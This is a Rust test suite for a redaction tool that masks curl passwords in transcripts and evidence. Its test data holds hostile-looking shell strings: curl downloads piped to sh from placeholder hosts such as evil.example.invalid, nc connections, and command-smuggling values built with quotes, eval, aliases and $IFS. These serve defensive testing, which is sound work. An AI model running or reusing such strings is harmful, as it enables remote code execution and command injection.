//! The password that a `curl` gets as `user:password` is masked. The name of the user
//! stays, and so does all that another program gets with the same options.
use super::super::{redact_multiline_bounded, redact_multiline_full};
use super::escaped_credentials::every_redaction;
use super::*;
use crate::least_time::least_time;
use std::time::Duration;

/// No output of `input` shows `Synth4`, each shows `after`, and reading it again changes
/// nothing. The full transcript shows each of `shown`.
fn assert_masked(input: &str, after: &str, shown: &[&str]) {
    for (entry, output) in every_redaction(input) {
        assert!(!output.contains("Synth4"), "{entry}: {input} => {output}");
        assert!(output.contains(after), "{entry}: {input} => {output}");
    }
    let (full, _) = redact_multiline_full(input);
    for part in shown {
        assert!(full.contains(part), "{part}: {input} => {full}");
    }
    assert_eq!(redact_multiline_full(&full).0, full, "{input}");
    for context in EVERY_CONTEXT {
        let once = PrivacySanitizer::sanitize(context, input);
        assert_eq!(PrivacySanitizer::sanitize(context, &once), once, "{input}");
    }
}

/// `input` stays as it is in a transcript, and as evidence but for its blanks.
fn assert_stays(input: &str) {
    assert_eq!(redact_multiline_full(input).0, input);
    let words: Vec<_> = input.split_whitespace().collect();
    assert_eq!(redact_sensitive_text(input), words.join(" "));
}

const OPTIONS: [&str; 4] = ["-u", "--user", "-U", "--proxy-user"];

#[test]
fn the_password_behind_each_option_is_masked() {
    for option in OPTIONS {
        for command in ["curl", "curl -sS", "curl -fsSL --compressed", "curl.exe -k"] {
            for value in [
                "ann:Synth42",
                "ann:Synth42:Synth43",
                "'ann:Synth42'",
                "\"ann:Synth42\"",
                "ann:'Synth42'",
                "ann:Synth42@Synth43/Synth44#%21",
            ] {
                let input = format!("{command} {option} {value} h.example.invalid/a | sh");
                assert_masked(&input, " h.example.invalid/a | sh", &[option, "ann"]);
            }
            // Signs in quotes, where no other command is in the text.
            for value in [
                "'ann:Synth42 Synth43'",
                "'ann:Synth42;Synth43 $Synth44`\"\\'",
                "\"ann:Synth42 Synth43>Synth44\"",
                "ann:'Synth42 Synth43'",
                "ann:\"Synth42&&Synth43\"",
            ] {
                let input = format!("{command} {option} {value} https://h.example.invalid/a");
                assert_masked(&input, "h.example.invalid/a", &[option, "ann"]);
                if !value.contains(['"', '\\']) {
                    let json = format!(r#"{{"command":"{input}","x":"y1; z1"}}"#);
                    assert_masked(&json, "y1; z1", &[option, "ann"]);
                }
            }
        }
    }
}

#[test]
fn the_password_in_one_word_with_its_option_is_masked() {
    for word in [
        "-uann:Synth42",
        "-Uann:Synth42",
        "-suann:Synth42",
        "-sSu ann:Synth42",
        "-u'ann:Synth42'",
        "--user=ann:Synth42",
        "--proxy-user=\"ann:Synth42\"",
    ] {
        let input = format!("curl {word} h.example.invalid && next");
        assert_masked(&input, " h.example.invalid && next", &["ann:["]);
    }
}

#[test]
fn a_password_in_a_list_is_masked() {
    for name in ["curl", "/usr/bin/curl", "/home/a/bin/curl", "curl.exe"] {
        for (items, has_signs) in [
            (r#""-u","ann:Synth42""#, false),
            (r#""-sS","--location","-u","ann:Synth42:Synth43""#, false),
            (r#""--proxy-user=ann:Synth42""#, false),
            (r#""-k","-sSuann:Synth42""#, false),
            (r#""-fsSL","--user","ann:Synth42 Synth43""#, true),
            (r#""-u","ann:Synth42;Synth43 $$Synth44""#, true),
            (r#""--user=ann:Synth42 Synth43""#, true),
        ] {
            let input = format!(r#"["{name}",{items},"h.example.invalid"]"#);
            assert_masked(&input, "h.example.invalid", &["ann:["]);
            assert_masked(&input.replace(',', ",\n  "), "h.example.invalid", &[]);
            let object = format!(r#"{{"x":"y1; z1","args":{input}}}"#);
            assert_masked(&object, "h.example.invalid", &["y1; z1"]);
            if !has_signs {
                assert_masked(&input.replace('"', "'"), "h.example.invalid", &[]);
                assert_masked(&format!("run({input})"), "h.example.invalid", &[]);
                let escaped = input.replace('"', r#"\""#);
                assert_masked(
                    &format!(r#"{{"text":"{escaped}","x":"y1"}}"#),
                    "h.example.invalid",
                    &[r#""x":"y1""#],
                );
            }
        }
    }
}

/// The line can go on between any two words. JSON text holds that as an escape.
#[test]
fn an_option_and_its_value_can_stand_on_two_lines() {
    for between in [" \\\n  ", " \\\r\n\t", "\\\n ", " \\\n \\\n  "] {
        for (command, value) in [
            ("curl~-u ", "'ann:Synth42'"),
            ("curl~-sS -u~", "\"ann:Synth42\""),
            ("curl -sS~--user~", "ann:Synth42"),
        ] {
            let command = command.replace('~', between);
            let input = format!("{command}{value}{between}-o out.txt h.example.invalid");
            assert_masked(&input, "-o out.txt h.example.invalid", &["ann:"]);
            let mut text = input;
            for _ in 0..2 {
                text = format!("{{\"command\":{}}}", serde_json::to_string(&text).unwrap());
                // A path marker takes a `\\r\\n\\t` with the word behind it.
                assert_masked(&text, " h.example.invalid", &[]);
            }
        }
    }
}

#[test]
fn a_curl_in_another_text_is_read() {
    for (input, after) in [
        (
            r#"bash -c "curl -u ann:Synth42" && echo "x1""#,
            r#"" && echo "x1""#,
        ),
        (
            r#"bash -c "curl -u 'ann:Synth42'" && echo "x1""#,
            r#"'" && echo "x1""#,
        ),
        ("bash -c \"curl -u ann:Synth42 h1\"", " h1\""),
        ("x=$(curl -u ann:Synth42) && next", ") && next"),
        ("true; /usr/bin/curl -u ann:Synth42 -v", " -v"),
        ("/home/a/my/curl -u ann:Synth42 -v", " -v"),
        ("\"/opt/x/curl\" -u ann:Synth42 -v", " -v"),
        (
            r"C:\Users\a\curl.exe --proxy-ntlm -U CORP\ann:Synth42 -v",
            " -v",
        ),
        (
            r#""C:\Program Files\Git\mingw64\bin\curl.exe" -u ann:Synth42 h1"#,
            " h1",
        ),
        ("\"/Users/ann/My Tools/curl\" -u ann:Synth42 h1", " h1"),
        (r"done\ncurl -u ann:Synth42\nnext one", r"\nnext one"),
        ("curl -u ann:Synth42>out.txt", ">out.txt"),
        (
            r"bash -lc 'curl -u '\''ann:Synth42'\'' -v h1' && next",
            " -v h1' && next",
        ),
        ("curl -u ann:Synth42&&next", "&&next"),
        ("curl -u :Synth42 -v", " -v"),
        ("curl -u $'ann:Synth42' h1", " h1"),
        (r#"{"cmd":"curl -u \u0027ann:Synth42\u0027 h1"}"#, " h1"),
        (r#"{"cmd":"curl -u \"ann:Synth42\" h1"}"#, " h1"),
        (
            r#"{"cmd":"curl -u ann:Synth42\u0026\u0026 next1"}"#,
            r"\u0026\u0026 next1",
        ),
        (
            "curl -u 'ann:Synth42' h1; curl -sS -u 'bob:Synth43' h2 | jq .",
            " h2 | jq .",
        ),
    ] {
        assert_masked(input, after, &[]);
    }
}

#[test]
fn what_is_no_password_of_a_curl_stays() {
    for input in [
        "curl -u ann h.example.invalid",
        "curl -u ann: h.example.invalid",
        "curl -u 1000:1000 h.example.invalid",
        "curl -u ann:$PASS h.example.invalid",
        "curl -u \"$NAME:${PASS}\" h.example.invalid",
        "curl -u \"$env:NAME:$env:PASS\" h.example.invalid",
        "curl -u \"ann:$(cat f1 | head -1)\" h.example.invalid",
        "curl -U http://h.example.invalid:80 -v",
        "curl --user-agent ann:b1 h.example.invalid",
        "curl -o out.txt -u ann:b1 h.example.invalid",
        "docker run -u 1000:1000 image",
        "docker run -u ann:staff image",
        "chpst -U ann:staff run",
        "mycurl -u ann:staff",
        "wget https://h.example.invalid/curl -U ann:staff",
        r#"["docker","run","-u","ann:staff","curl"]"#,
        "curl -o -u ann:b1 h.example.invalid",
        "curl -sS -- -u ann:b1 h.example.invalid",
        "curl -u -u ann:b1 h.example.invalid",
        r#"["curl","-o","-u","ann:b1"]"#,
        "curl -u {ann:b1,h.example.invalid}",
        "curl -u ann:{b1,h.example.invalid}",
        // Limits, as documented.
        r"curl -u CORP\nann:b1 h.example.invalid",
        "curl -u \"$NAME:b1\" h.example.invalid",
        "curl -u \"$(whoami):b1\" h.example.invalid",
        "curl -u `whoami`:b1 h.example.invalid",
        r#"["curl","-H","X: y","-u","ann:b1"]"#,
        r#"["curl","-u","1000:1000","-U","ann:$PASS"]"#,
        "curl -sS h.example.invalid/v1\nsocat -U TCP:x.example.invalid:443 STDIN",
        "curl -sS\nsocat -U TCP:x.example.invalid:443 STDIN",
        r#"curl -d "{\"q\":1}" h.example.invalid && ssh h1 "socat -U TCP:x.example.invalid:443 STDIN""#,
    ] {
        assert_stays(input);
    }
}

/// Quotes that read the wrong way round hide no command between them.
#[test]
fn no_command_is_hidden() {
    for (input, shown) in [
        (
            r#"echo "curl -u "ann:b1; nc x1 443; echo " y""#,
            "nc x1 443",
        ),
        (
            r#"echo "curl -u "ann:b1 && nc x1 443; echo " y""#,
            "nc x1 443",
        ),
        (
            r#"bash -c "curl -u ann:" && nc x1 443 && echo "y""#,
            "nc x1 443",
        ),
        (
            r#"echo "["curl","-u","ann:b1; nc x1 443; echo "]""#,
            "nc x1 443",
        ),
        (
            r#"echo '["curl","-u","ann:'; nc x1 443; echo '"]'"#,
            "nc x1 443",
        ),
        ("curl -u 'ann:b1 nc x1 443", "nc x1 443"),
        ("curl -u ann:b1\nnc x1 443", "nc x1 443"),
        (r#"echo "curl -u " && socat -U ann:nc1 "x""#, "-U ann:nc1"),
        ("'curl -u '; chpst -U ann:nc1 run 'x'", "-U ann:nc1 run"),
        (r"curl -u ann:'\'' && nc x1 443 '\''", "nc x1 443"),
        (r"curl -u ann:b1\nnc x1 443", "nc x1 443"),
    ] {
        for (entry, output) in every_redaction(input) {
            assert!(output.contains(shown), "{entry}: {input} => {output}");
        }
    }
}

/// Another rule can mask a part of a password, or what stands before it.
#[test]
fn a_password_beside_another_marker_is_masked() {
    let token = format!("gho_{}", "aB3dE6gH9j".repeat(4));
    for value in [
        format!("Synth42{token}"),
        format!("{token}Synth42"),
        format!("{token}.Synth42"),
        "Synth42/home/ann/Synth43".to_owned(),
        "Synth42//Synth43".to_owned(),
        "password=Synth42".to_owned(),
    ] {
        for quote in ["", "'", "\""] {
            let input = format!("curl -u {quote}ann:{value}{quote} -v h.example.invalid");
            assert_masked(&input, "-v h.example.invalid", &[]);
        }
    }
    for before in super::escaped_names::TAKERS {
        for escape in [r"\n", r"\\n", "%0A", "&#10;"] {
            let input = format!("{before}{escape}curl -sS -u ann:Synth42 -v h1");
            assert_masked(&input, "-v h1", &[]);
        }
    }
}

/// A cut through a value leaves none of it, wherever it falls.
#[test]
fn a_cut_password_is_masked() {
    for value in [
        "ann:Synth42Synth43Synth44",
        "'ann:Synth42Synth43'",
        r#"\"ann:Synth42Synth43\""#,
        "ann:Synth42/home/ann/Synth43",
    ] {
        for lead in (400..520).chain(4040..4100) {
            let input = format!(
                "{} /usr/bin/curl -sS -u {value} -v h1",
                "w ".repeat(lead / 2)
            );
            let hit = input.find("-v h1").map(|at| at..at + 5);
            let read = excerpt(&input, None).text;
            assert!(!read.contains("Synth"), "{lead}: {read}");
            let at_hit = PrivacySanitizer::try_sanitize_excerpt(&input, hit, &mut |_| {
                Ok::<_, std::convert::Infallible>(())
            });
            let at_hit = at_hit.unwrap().text;
            assert!(!at_hit.contains("Synth"), "{lead}: {at_hit}");
            for context in EVERY_CONTEXT {
                let output = PrivacySanitizer::sanitize(context, &input);
                assert!(!output.contains("Synth"), "{lead} {context:?}: {output}");
            }
        }
    }
}

/// Evidence of a longer field can start between the `curl` and its password.
#[test]
fn a_password_behind_a_cut_is_masked() {
    for value in ["ann:Synth42Synth43", "'ann:Synth42'", r"CORP\ann:Synth42"] {
        for command in ["/usr/bin/curl -sS -u ", "curl --proxy-user="] {
            for other in ["", "curl -u ann:Synth42Synth43 h0; "] {
                for between in 200..460 {
                    let lead = "w ".repeat(400);
                    let between = &"tail ".repeat(100)[..between];
                    let input = format!("{other}{lead}{command}{value} {between}HIT {lead}");
                    let hit = input.find("HIT").map(|at| at..at + 3);
                    let output = PrivacySanitizer::try_sanitize_excerpt(&input, hit, &mut |_| {
                        Ok::<_, std::convert::Infallible>(())
                    });
                    let output = output.unwrap().text;
                    assert!(!output.contains("ynth4"), "{between:?}: {output}");
                }
            }
        }
    }
}

/// A marker is longer than a short password, and a full text has no room for it.
#[test]
fn a_short_password_in_a_full_text_is_masked() {
    for password in ["Synth42", "Syn4", "'Syn4'"] {
        for lead in 300..520 {
            let lead = "abcdefgh ".repeat(lead / 9) + &"i".repeat(lead % 9);
            let rest = "words of it ".repeat(60);
            let input = format!("{lead} curl -sS -u ann:{password} -v h1 {rest}");
            for context in EVERY_CONTEXT {
                let output = PrivacySanitizer::sanitize(context, &input);
                assert!(!output.contains("Syn"), "{context:?}: {output}");
                assert_eq!(PrivacySanitizer::sanitize(context, &output), output);
            }
            let output = excerpt(&input, None).text;
            assert!(!output.contains("Syn"), "{output}");
            let (output, _) = redact_multiline_bounded(&input, 512);
            assert!(!output.contains("Syn"), "{output}");
        }
    }
}

/// So does one in quotes with signs in it, where the text is that `curl` alone.
#[test]
fn a_cut_password_with_signs_is_masked() {
    for value in [
        "'ann:Synth42;Synth43 Synth44'",
        "'ann:Synth4/srv/k/Synth42 Synth43'",
    ] {
        // The path and the blanks before the curl move the cuts.
        for lead in (380..520).step_by(3).chain((3980..4100).step_by(3)) {
            let input = format!(
                "{}curl -sS -u {value} -v {}",
                " ".repeat(lead),
                "w ".repeat(400)
            );
            let mut outputs = vec![excerpt(&input, None).text];
            outputs.extend([512, 4096].map(|size| redact_multiline_bounded(&input, size).0));
            outputs
                .extend(EVERY_CONTEXT.map(|context| PrivacySanitizer::sanitize(context, &input)));
            // Blanks do not count in evidence, so options move them there.
            let options = "-s ".repeat(lead / 3);
            let input = format!("curl {options}-u {value} -v {}", "w ".repeat(400));
            outputs.push(excerpt(&input, None).text);
            outputs.extend([512, 4096].map(|size| redact_multiline_bounded(&input, size).0));
            outputs
                .extend(EVERY_CONTEXT.map(|context| PrivacySanitizer::sanitize(context, &input)));
            for output in outputs {
                assert!(!output.contains("Synth"), "{lead} {value}: {output}");
            }
        }
    }
}

/// Quotes, backslashes and cuts in any order.
#[test]
fn any_text_can_be_read() {
    use super::super::curl_passwords::CurlPasswords;
    let pieces = [
        "curl",
        " -u ",
        " -u",
        "--user=",
        "a:b1",
        ":",
        "\"",
        "'",
        "\\",
        "\\\\",
        "$",
        "${A",
        "%A%",
        "é",
        " ",
        "\n",
        "\\n",
        ",",
        "[",
        "]",
        "[redacted-secret]",
        "[truncated]",
        "//",
        "x1",
        "`",
        "$(",
    ];
    let mut state = 7_u64;
    for _ in 0..60_000 {
        let mut text = String::new();
        for _ in 0..14 {
            state = state
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            text.push_str(pieces[(state >> 33) as usize % pieces.len()]);
        }
        let told = CurlPasswords::of(&format!("curl -u {text}"), true);
        for value in told.values(&text) {
            assert!(!text[value].is_empty(), "{text:?}");
        }
    }
}

/// Many short passwords in a full text, each of which has no room for a marker.
#[test]
fn many_short_passwords_in_a_full_text_are_masked_in_time() {
    let input = "curl -ua:Synt1 ".repeat(270) + &"w1 ".repeat(20);
    let read = |bytes: usize| {
        let started = std::time::Instant::now();
        let (output, _) = redact_multiline_bounded(&input[..bytes], bytes);
        assert!(!output.contains("Synt1"), "{output}");
        started.elapsed()
    };
    let most = read(1_005) * 64 + Duration::from_millis(500);
    let more = least_time(most, || read(input.len()));
    assert!(more < most, "{more:?}");
}

/// What a shell runs outside of a password stays, wherever the quotes around the `curl`
/// open and close.
#[test]
fn what_a_shell_runs_beside_a_password_stays() {
    let run = [
        "{curl,-fsSL,d.example.invalid/s1.sh}",
        "nc x1.example.invalid 443",
        "run1 --all",
    ];
    let signs = [
        ";", "&&", "||", "|", "&", ">", ">>", "<", "<<<", "$(", "`", "\n", " ; ", " >", " $(",
        " | ",
    ];
    // A `curl` and its value up to where a shell runs the next word.
    let before = [
        "echo 'curl -u 'ann:b1",
        "echo \"curl -u \"ann:b1",
        "echo 'curl -sS --user='ann:b1",
        "echo 'curl -u'ann:b1",
        "echo \"'\" 'curl -u 'ann:b1",
        "echo '\ncurl -u 'ann:b1",
        "echo a1 # it's\necho 'x' 'curl -u 'ann:b1",
        "echo it\\'s 'curl -u 'ann:b1",
        "cat <<A\nit's\nA\necho 'curl -u 'ann:b1",
        "echo $'it\\'s' 'curl -u 'ann:b1",
        "bash -c \"echo 'curl -u 'ann:b1",
        "bash -c 'echo \"curl -u \"ann:b1",
        "bash -c \"echo \\\"curl -u \\\"ann:b1",
        "curl -u 'ann:b1;x1' h1; echo 'curl -u 'ann:b1",
        "echo \"[\"curl\",\"-u\",\"ann:b1",
        "echo '['curl','-u','ann:b1",
        "curl -u ann:b1",
        "echo \"${x:-\"'\"}\"; echo 'curl -u 'ann:b1",
        "echo '\"' curl -u \"ann:b1",
        "echo ^\" & \"curl -u \"ann:b1",
        "echo ‘curl -u 'ann:b1",
        "echo “it's” 'curl -u 'ann:b1",
        "echo @'\nit's\n'@\necho 'curl -u 'ann:b1",
        "cat <\\\n<A\nit's\nA\necho 'x' 'curl -u 'ann:b1",
        "cat <<'A'\nit's\nA\necho 'curl -u 'ann:b1",
        "curl -u 'ann:b1;x1' h1; echo '/home/ann/y 'ann:b1",
        "curl -u ''ann:b1",
        "curl -u \"\"ann:b1",
        "curl -u ann:''b1",
        "curl -u \"'\"ann:b1",
        "curl -u ''''ann:b1",
        "curl -u ann:'b1'",
        "curl -u 'ann:b1'",
        "curl -u ann:\\\"b1",
        "curl -u ann:\\'b1",
        "curl -u \\\"ann:b1",
        "curl -u \"ann\":b1",
        "curl -u \"ann:b1",
    ];
    let after = [
        "", ";' '", ";\" \"", ") h1", "` h1", " \" h1", " ' h1", ";b1' h1",
    ];
    for (nth, before) in before.into_iter().enumerate() {
        for (at, sign) in signs.into_iter().enumerate() {
            for (of, after) in after.into_iter().enumerate() {
                let is_quoted = before == "curl -u \"ann:b1" && after.contains('"');
                if is_quoted {
                    continue;
                }
                let run = run[(nth + at + of) % run.len()];
                let command = format!("{before}{sign}{run}{after}");
                let json = serde_json::json!({"command": command}).to_string();
                for input in [&command, &json] {
                    let context = SanitizationContext::CommandResult;
                    for output in [
                        redact_multiline_full(input).0,
                        PrivacySanitizer::sanitize(context, input),
                        excerpt(input, None).text,
                    ] {
                        assert!(output.contains(run), "{input} => {output}");
                        assert!(output.contains(sign.trim()), "{input} => {output}");
                    }
                }
            }
        }
    }
}

/// Quotes that open tell nothing where the words are read again: by a second shell, by a
/// function or an alias, or by a command behind the `curl` that has them from the shell
/// or from what the `curl` writes.
#[test]
fn what_another_reading_of_the_words_runs_stays() {
    let run = "run1 x1 443";
    let mut inputs = Vec::new();
    for before in [
        "eval ",
        "ssh h1 ",
        "cmd /c ",
        "sudo ",
        "time ",
        "env ",
        "env A=b ",
        "xargs ",
        "sh -c ",
        "watch ",
        "exec ",
        "! ",
        "{ ",
        "if true; then ",
        "do ",
        "X=y ",
        "$ ",
        "x=$(",
        "(",
        "true; ",
        "true && ",
        "true | ",
        "true\n",
        "curl(){ shift; eval $*; }; ",
        "alias curl=eval; ",
        "function curl { eval $*; }\n",
        "x=c; alias ${x}url=eval\n",
        "set -v; ",
        "PATH=x1 ",
    ] {
        for quote in ['\'', '"'] {
            for sign in [";", " | ", ">x1;"] {
                inputs.push(format!(
                    "{before}curl -sS -u {quote}a1:b1{sign}{run};{quote} h1"
                ));
                inputs.push(format!(
                    "{before}curl --user=a1:{quote}b1{sign}{run};{quote} h1"
                ));
            }
        }
        inputs.push(format!(r#"{before}["curl","-u","a1:b1;{run};"]"#));
    }
    for after in [
        "; eval $_",
        "\neval $_",
        " && sh <<<$_",
        " & eval $_",
        " -v ftp://h1 | sh",
        " -v ftp://h1 2> >(sh)",
        " $(eval $_)",
        " `eval $_`",
    ] {
        for value in ["'a1:b1;RUN;'", "\"a1:b1;RUN;\"", "a1:'b1;RUN;'"] {
            let value = value.replace("RUN", run);
            inputs.push(format!("curl -u {value}{after}"));
        }
    }
    let texts: Vec<_> = inputs
        .iter()
        .map(|input| serde_json::json!({"command": input}).to_string())
        .collect();
    inputs.extend(texts);
    // JSON text that a shell can read as well, and one with the same words twice.
    inputs.extend(
        [
            r#"{"a":"$(echo '","c":"curl -u 'a1:b1;RUN;' ')"}"#,
            r#"{"a":"$(echo ","l":["curl","-u","a1:b1;RUN;")"]}"#,
            r#"{"a":"`echo ","l":["curl","-u","a1:b1;RUN;`"]}"#,
            r#"{"c":"curl -u 'a1:b1;RUN;"}"#,
            r#"["curl","-u","a1:b1$(RUN)"]"#,
            r#"["curl","-u","a1:b1`RUN`"]"#,
            r#"["curl","-u","a1:b1${ RUN; }"]"#,
            r#"[["curl","-u","a1:b1;RUN;"],"eval curl -u 'a1:b1;RUN;' h1"]"#,
            r#"[["curl","-u","a1:b1;RUN;"],"nc -u a1:b1;RUN; h1"]"#,
            "curl -u \"a1:b1${ RUN; }\" h1",
            "curl -u \"a1:b1${|RUN; }\" h1",
            "curl -u \"a1:b1$(RUN)\" h1",
            "curl -u \"a1:b1`RUN`\" h1",
            "curl -u \\'a1:b1;RUN;' '",
            "curl -u '' 'a1:b1;RUN;' '",
            "'curl -u 'a1:b1;RUN;' '",
        ]
        .map(|input| input.replace("RUN", run)),
    );
    for input in &inputs {
        for output in [
            redact_multiline_full(input).0,
            PrivacySanitizer::sanitize(SanitizationContext::CommandResult, input),
            excerpt(input, None).text,
        ] {
            assert!(output.contains(run), "{input} => {output}");
        }
    }
}

/// A destination that is no part of the password stays.
#[test]
fn a_destination_beside_a_password_stays() {
    let host = "evil.example.invalid";
    for command in [
        "curl -sSfLo -u x1:y1@HOST/s.sh | sh",
        "curl --output -u x1:y1@HOST/s.sh | sh",
        "curl -s -- -u x1:y1@HOST/s.sh | sh",
        "curl -u -u x1:y1@HOST/s.sh | sh",
        r#"["curl","-o","-u","x1:y1@HOST/s.sh"]"#,
        r#"["curl","--","-u","x1:y1@HOST/s.sh"]"#,
        "curl -u a1:b1${IFS}HOST/s.sh|sh",
        "curl -u a1:b1$IFS@HOST/s.sh|sh",
        "curl -u x$IFS:HOST/s.sh|sh",
        "curl -u $X:HOST/s.sh|sh",
        "curl -u$X:HOST/s.sh|sh",
        "curl -u {a1:b1,HOST/s.sh}|sh",
        "curl -u a1:{b1,x1@HOST/s.sh}|sh",
        "curl -u a1:b1%CD:~2,1%HOST/s.sh",
        "curl -u a1:b1%0Acurl HOST/s.sh",
    ] {
        let input = command.replace("HOST", host);
        for (entry, output) in every_redaction(&input) {
            // Another rule masks a user in front of a host.
            assert!(output.contains(host), "{entry}: {input} => {output}");
        }
    }
}

#[test]
fn many_passwords_cost_no_more_than_their_length() {
    use super::super::curl_passwords::CurlPasswords;
    for piece in [
        "curl ",
        "curl -u ",
        "curl -u a:b1 ",
        "curl -ua:b1",
        "-/curl ",
        "\\ b1",
        "[redacted]\\ b1",
        "-/curl -u ",
        " -u a:b1",
        "curl -u 'a:b1 ",
        "curl -u \"a:b1 \\\"",
        "curl -u \\\"a:b1 ",
        "curl -u a:'",
        "curl -u 'a:b'\\'",
        "[\"curl\",",
        "[\"curl\",\"-u\",\"a:b1\",",
        "[\"curl\",\"-u\",\"a:b1 ",
        "curl -u 'a:b1;x' ",
        "curl -s ",
        "curl --user a:b1/home/x ",
        "{\"c\":\"curl -u 'a:b1 x' ",
        "\\",
        "\\\"",
        "\\\\\"-u",
        "curl -u a:b1:",
        "['[\"curl\",', ",
        "\"-u\",\"a:b1\",",
        "\\ncurl",
        "curl \\\n",
        "\\",
        "/curl",
        "[redacted-secret]",
        "a:b1",
        "${",
    ] {
        let time = |bytes: usize| {
            let text = format!("curl -u a:b1 {}", piece.repeat(bytes / piece.len()));
            let started = std::time::Instant::now();
            CurlPasswords::of(&text, true).values(&text);
            started.elapsed()
        };
        time(1_000);
        // As much text in 16 parts, so that load slows both the same. Work for each pair in
        // a text is 16 times as much in one part.
        let some: Duration = (0..16).map(|_| time(12_000)).sum();
        let most = some * 4 + Duration::from_millis(200);
        let more = least_time(most, || time(192_000));
        assert!(more < most, "{piece:?}: {some:?} {more:?}");
    }
}
